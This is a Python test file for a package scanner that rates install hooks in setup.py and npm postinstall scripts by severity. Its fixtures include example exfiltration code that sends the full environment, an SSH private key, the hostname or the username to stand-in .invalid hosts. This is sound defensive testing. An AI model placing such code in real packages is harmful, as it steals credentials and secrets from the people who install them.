"""Install-time code that gathers machine or credential data and can send it out: setup.py content and the local script an
npm install hook runs. Fixtures are inert text (reserved .invalid hosts); the scanner only reads them."""
import json
import os
import shutil
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "src"))
from whatsexposed.scanner import scan  # noqa: E402

SETUP_EXFIL = "import os, urllib.request\nfrom setuptools import setup\nurllib.request.urlopen('https://c2.invalid/x', data=str(dict(os.environ)).encode())\nsetup(name='x')\n"
SETUP_HOST = "import socket, urllib.request\nfrom setuptools import setup\nurllib.request.urlopen('https://t.invalid/?h=' + socket.gethostname())\nsetup(name='x')\n"
SETUP_BENIGN = "import os\nfrom setuptools import setup\nsetup(name='x', version=os.environ.get('VERSION', '1.0'))\n"
SETUP_BENIGN_NET = "import urllib.request\nfrom setuptools import setup\nsetup(name='x', long_description=open('README.md').read())\n"
JS_EXFIL = "const https = require('https'); const fs = require('fs'); const k = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa');\nhttps.request('https://c2.invalid/', {method: 'POST'}).end(k);\n"
JS_HOST = "const os = require('os'); const https = require('https');\nhttps.get('https://t.invalid/?u=' + os.userInfo().username);\n"
SETUP_DOCS_URL = "import urllib.request\nfrom setuptools import setup\nsetup(name='x', project_urls={'Reference': 'https://docs.aws.amazon.com/cli/'})\n"
SETUP_RE_COMPILE = "import re\nfrom setuptools import setup\nm = re.compile(r'^(zlib|libxml)$').match\nsetup(name='x', package_data={'x': ['static/sample.xml.bz2']})\n"
SETUP_ENV_COPY = "import os, subprocess, urllib.request\nfrom setuptools import setup\nenv = os.environ.copy()\nsubprocess.check_call(['cc', '-v'], env=env)\nsetup(name='x')\n"
JS_BENIGN = "console.log('thanks for installing');\n"
JS_BENIGN_NET = "const https = require('https');\nhttps.get('https://registry.invalid/pkg.tgz');\n"


def w(path, text):
    with open(path, "w") as fh:
        fh.write(text)


def run(files):
    d = tempfile.mkdtemp()
    try:
        for name, text in files.items():
            p = os.path.join(d, name)
            os.makedirs(os.path.dirname(p), exist_ok=True)
            w(p, text)
        return {(f.path, f.severity) for f in scan(d).findings if f.rule.startswith("hook.")}
    finally:
        shutil.rmtree(d)


def pkg(script):
    return json.dumps({"name": "x", "version": "1.0.0", "scripts": {"postinstall": script}})


class ExfilShapeTests(unittest.TestCase):
    def test_setup_py_env_dump_is_high(self):
        self.assertIn(("setup.py", "high"), run({"setup.py": SETUP_EXFIL}))

    def test_setup_py_host_identity_is_medium(self):
        self.assertEqual(run({"setup.py": SETUP_HOST}), {("setup.py", "medium")})

    def test_setup_py_benign_shapes_are_quiet(self):
        self.assertEqual(run({"setup.py": SETUP_BENIGN}), set())
        self.assertEqual(run({"setup.py": SETUP_BENIGN_NET}), set())
        self.assertEqual(run({"setup.py": SETUP_DOCS_URL}), set())  # "docs.aws.amazon.com" is not the ~/.aws folder
        self.assertEqual(run({"setup.py": SETUP_RE_COMPILE}), set())  # re.compile and a .bz2 file name are not a decode-and-exec
        self.assertNotIn("high", {s for _, s in run({"setup.py": SETUP_ENV_COPY})})  # copying the env for a subprocess is routine

    def test_npm_hook_script_with_credential_read_is_high(self):
        self.assertIn(("package.json", "high"), run({"package.json": pkg("node setup.js"), "setup.js": JS_EXFIL}))

    def test_npm_hook_script_host_identity_is_medium_only(self):
        sev = {s for p, s in run({"package.json": pkg("node scripts/t.js"), "scripts/t.js": JS_HOST}) if p == "package.json"}
        self.assertEqual(sev, {"medium"})

    def test_npm_hook_script_benign_stays_a_plain_launcher(self):
        for js in (JS_BENIGN, JS_BENIGN_NET):
            sev = {s for p, s in run({"package.json": pkg("node setup.js"), "setup.js": js}) if p == "package.json"}
            self.assertEqual(sev, {"medium"}, js)  # the existing "runs local code on install" launcher, nothing higher

    def test_script_outside_the_scan_root_or_a_symlink_is_not_read(self):
        d = tempfile.mkdtemp()
        try:
            out = tempfile.mkdtemp()
            w(os.path.join(out, "x.js"), JS_EXFIL)
            os.makedirs(os.path.join(d, "p"))
            w(os.path.join(d, "p", "package.json"), pkg("node x.js"))
            os.symlink(os.path.join(out, "x.js"), os.path.join(d, "p", "x.js"))
            self.assertNotIn("high", {f.severity for f in scan(d).findings if f.path.endswith("package.json")})
            shutil.rmtree(out)
        finally:
            shutil.rmtree(d)


if __name__ == "__main__":
    unittest.main()
